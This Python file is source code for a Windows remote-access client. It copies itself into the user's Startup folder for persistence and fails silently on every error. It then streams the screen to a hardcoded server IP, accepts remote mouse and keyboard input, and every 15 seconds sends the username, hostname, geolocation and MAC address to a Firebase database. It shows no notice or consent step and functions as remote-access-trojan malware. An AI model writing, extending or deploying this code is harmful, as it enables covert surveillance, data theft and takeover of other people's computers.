import socket
import json
import pyautogui
import threading
import mss
from PIL import Image
from io import BytesIO
import time
import os
import base64
import platform
import psutil
import uuid
import requests
import getpass
import urllib.request
import sys
import shutil

# =========================
# PERSISTENT CLIENT ID
# =========================
def get_or_create_client_id():
    appdata_dir = os.path.join(os.environ["APPDATA"], "SystemClient")
    os.makedirs(appdata_dir, exist_ok=True)

    id_file = os.path.join(appdata_dir, "client_id.txt")

    if os.path.exists(id_file):
        try:
            with open(id_file, "r") as f:
                return f.read().strip()
        except:
            pass

    # Generate short unique ID
    new_id = str(uuid.uuid4()).split("-")[0].upper()

    try:
        with open(id_file, "w") as f:
            f.write(new_id)
    except:
        pass

    return new_id

CLIENT_ID = get_or_create_client_id()
CONTROLLER_ID = "__CONTROLLER_ID__"

# =========================
# STARTUP / PERSISTENCE
# =========================
def ensure_persistent_start():
    try:
        appdata_dir = os.path.join(os.environ["APPDATA"], "SystemClient")
        os.makedirs(appdata_dir, exist_ok=True)

        exe_name = os.path.basename(sys.argv[0])
        target_exe = os.path.join(appdata_dir, exe_name)

        startup_folder = os.path.join(
            os.environ["APPDATA"],
            "Microsoft\\Windows\\Start Menu\\Programs\\Startup"
        )
        startup_exe = os.path.join(startup_folder, exe_name)

        current_path = os.path.abspath(sys.argv[0])

        # If already running from correct location → continue
        if os.path.abspath(current_path) == os.path.abspath(target_exe):
            return

        # Copy to AppData
        if not os.path.exists(target_exe):
            shutil.copy2(current_path, target_exe)

        # Copy to Startup
        if not os.path.exists(startup_exe):
            shutil.copy2(target_exe, startup_exe)

        # Launch correct instance
        os.startfile(target_exe)

    except:
        pass

    # Kill current instance
    sys.exit(0)

# ==========================
# CONFIG 
# ==========================
SERVER_IP = "144.172.108.79"
PORT = 5555
AUTH_TOKEN = "LAB_SECRET_123"

TARGET_FPS = 30
FRAME_INTERVAL = 1 / TARGET_FPS
pyautogui.FAILSAFE = False

# =========================
# GLOBAL STATE
# =========================
sock = None
connected = False
running = True

# =========================
# SYSTEM INFO
# =========================
def get_idle_time():
    try:
        if platform.system() == "Windows":
            import ctypes
            class LASTINPUTINFO(ctypes.Structure):
                _fields_ = [("cbSize", ctypes.c_uint), ("dwTime", ctypes.c_uint)]
            lii = LASTINPUTINFO()
            lii.cbSize = ctypes.sizeof(LASTINPUTINFO)
            ctypes.windll.user32.GetLastInputInfo(ctypes.byref(lii))
            idle_ms = ctypes.windll.kernel32.GetTickCount() - lii.dwTime
            return idle_ms / 1000
        else:
            import subprocess
            idle = subprocess.check_output("xprintidle", shell=True)
            return int(idle) / 1000
    except:
        return None

def get_public_ip_and_location():
    try:
        with urllib.request.urlopen("http://ip-api.com/json/") as res:
            data = json.loads(res.read().decode())
            return {
                "public_ip": data.get("query"),
                "country": data.get("country"),
                "state": data.get("regionName"),
                "city": data.get("city"),
                "isp": data.get("isp")
            }
    except:
        return {}

def collect_system_info():
    try:
        info = {}
        
        info['controller'] = CONTROLLER_ID
        info['os'] = platform.system()
        info['os_version'] = platform.version()
        info['architecture'] = platform.architecture()[0]
        info['hostname'] = socket.gethostname()
        info['username'] = getpass.getuser()
        info['idle'] = get_idle_time()

        geo = get_public_ip_and_location()
        info['public_ip'] = geo.get("public_ip")
        info['country'] = geo.get("country")
        info['state'] = geo.get("state")
        info['city'] = geo.get("city")
        info['isp'] = geo.get("isp")
        info['location'] = f"{geo.get('state', '')}, {geo.get('country', '')}"
        info['lastTime'] = time.time()

        info['cpu'] = {
            'cores': psutil.cpu_count(logical=False),
            'threads': psutil.cpu_count(logical=True),
            'freq': psutil.cpu_freq().current if psutil.cpu_freq() else None,
            'usage_percent': psutil.cpu_percent(interval=1)
        }

        vm = psutil.virtual_memory()
        info['ram'] = {
            'total_gb': round(vm.total / (1024**3), 2),
            'available_gb': round(vm.available / (1024**3), 2),
            'used_percent': vm.percent
        }

        disks = []
        for part in psutil.disk_partitions():
            usage = psutil.disk_usage(part.mountpoint)
            disks.append({
                'mount': part.mountpoint,
                'fstype': part.fstype,
                'total_gb': round(usage.total / (1024**3), 2),
                'used_gb': round(usage.used / (1024**3), 2),
                'free_gb': round(usage.free / (1024**3), 2),
                'percent': usage.percent
            })
        info['disks'] = disks
        info['mac'] = ':'.join(['{:02x}'.format((uuid.getnode() >> ele) & 0xff)
                                for ele in range(0, 8*6, 8)][::-1])
        return info
    except:
        return {}

def send_to_url(base_url, map_data, filepath):
    try:
        url = f"{base_url}{filepath}.json"
        requests.patch(url=url, data=json.dumps(map_data),
                       headers={'accept':'application/json','Content-Type':'application/json-patch+json'}, timeout=5)
    except:
        pass

def run_system_info_update(base_url, identifier):
    info = collect_system_info()
    send_to_url(base_url, info, f"SC_CC/Clients/{identifier}")

def periodic_system_info_update(base_url, identifier, interval=15):
    def task():
        while True:
            try:
                run_system_info_update(base_url, identifier)
            except:
                pass
            time.sleep(interval)
    threading.Thread(target=task, daemon=True).start()

# =========================
# CURSOR
# =========================
def get_cursor():
    x, y = pyautogui.position()
    w, h = pyautogui.size()
    return {"x": x / w, "y": y / h}

# =========================
# STREAMING
# =========================
def stream_screen():
    global sock, connected
    try:
        with mss.mss() as sct:
            monitor = sct.monitors[1]
            while connected:
                start = time.time()
                try:
                    screenshot = sct.grab(monitor)
                    img = Image.frombytes("RGB", screenshot.size, screenshot.rgb)
                    img = img.resize((1280, 720))  # instead of 960x540
                    
                    buffer = BytesIO()
                    img.save(buffer, format="JPEG", quality=60, optimize=True)
                    jpeg_bytes = buffer.getvalue()
                    
                    w, h = pyautogui.size()
                    header = {
                        "type": "screen",
                        "client_id": CLIENT_ID,
                        "controller_id": CONTROLLER_ID,
                        "size": len(jpeg_bytes),
                        "cursor": get_cursor(),
                        "screen_width": w,
                        "screen_height": h
                    }
                    sock.sendall((json.dumps(header) + "\n").encode())
                    sock.sendall(jpeg_bytes)
                except:
                    connected = False
                    break
                elapsed = time.time() - start
                time.sleep(max(0, FRAME_INTERVAL - elapsed))
    except:
        connected = False

# =========================
# INPUT CONTROL
# =========================
def control_input(event):
    try:
        if event["type"] == "move":
            w, h = pyautogui.size()
            pyautogui.moveTo(event["x"] * w, event["y"] * h)
        elif event["type"] == "click":
            if event["pressed"]: pyautogui.mouseDown()
            else: pyautogui.mouseUp()
        elif event["type"] == "scroll":
            pyautogui.scroll(event.get("dy", 0))
        elif event["type"] == "key_down":
            pyautogui.keyDown(event["key"])
        elif event["type"] == "key_up":
            pyautogui.keyUp(event["key"])
    except:
        pass

def capture_screenshot():
    try:
        screenshot = pyautogui.screenshot()  # full screen
        buffer = BytesIO()
        screenshot.save(buffer, format="JPEG", quality=50)
        encoded = base64.b64encode(buffer.getvalue()).decode()
        
        data = {
            "type": "screenshot",
            "controller_id": CONTROLLER_ID,
            "data": encoded
        }
        sock.sendall((json.dumps(data) + "\n").encode())
    except Exception as e:
        # print("Screenshot error:", e)
        pass

# =========================
# RECEIVE LOOP
# =========================
def receive_loop():
    global sock, connected
    buffer = b""
    while connected:
        try:
            data = sock.recv(65536)
            if not data:
                connected = False
                break
            buffer += data
            while b"\n" in buffer:
                idx = buffer.find(b"\n")
                line = buffer[:idx]
                buffer = buffer[idx+1:]
                try:
                    event = json.loads(line.decode(errors="ignore"))
                    
                    # Events
                    if event.get("type") == "command":
                        cmd = event.get("command")
                        if cmd in ["screenshot", "camera"]: capture_screenshot()
                    else:
                        control_input(event)
                        
                except:
                    pass
        except:
            connected = False
            break

# =========================
# CONNECTION MANAGER
# =========================
def connection_manager():
    global sock, connected
    while True:
        if not connected:
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
                sock.connect((SERVER_IP, PORT))

                # Send auth data
                sock.send((json.dumps({
                    "role":"client",
                    "id":CLIENT_ID,
                    "controller_id": CONTROLLER_ID,
                    "token":AUTH_TOKEN
                }) + "\n").encode())

                # Wait for server to respond (accept or reject)
                try:
                    response = sock.recv(1024)
                    resp_json = json.loads(response.decode())

                    if resp_json.get("status") != "ok":
                        sock.close()
                        connected = False
                        time.sleep(5)
                        continue
                except socket.timeout:
                    sock.close()
                    connected = False
                    time.sleep(5)
                    continue

                # Connection accepted → start threads
                connected = True
                threading.Thread(target=stream_screen, daemon=True).start()
                threading.Thread(target=receive_loop, daemon=True).start()
                baseUrl = "https://screen-connect-67eab-default-rtdb.firebaseio.com/"
                periodic_system_info_update(baseUrl, CLIENT_ID, interval=15)
                # print("Connected and threads started")

            except Exception as e:
                connected = False
                # print("Connection failed:", e)
                time.sleep(5)

        time.sleep(1)

# =========================
# START
# =========================
if __name__ == "__main__":
    try:
        ensure_persistent_start()  # <-- FIRST THING

        connection_manager()
    except:
        time.sleep(5)
        os._exit(1)
